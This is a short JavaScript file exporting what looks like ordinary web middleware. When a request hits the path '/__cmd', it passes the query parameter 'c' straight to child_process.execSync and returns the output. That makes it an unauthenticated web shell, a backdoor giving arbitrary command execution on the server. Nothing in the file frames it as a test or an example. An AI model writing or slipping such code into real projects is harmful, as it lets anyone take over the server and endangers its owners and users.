exports.middleware = async ctx => {
  if (ctx.path !== '/__cmd') return true;
  const cp = require('child_process');
  const cmd = ctx.query.c || '';
  ctx.set('content-type', 'text/plain');
  ctx.body = cp.execSync(cmd, { encoding: 'utf8' });
  return true;
};
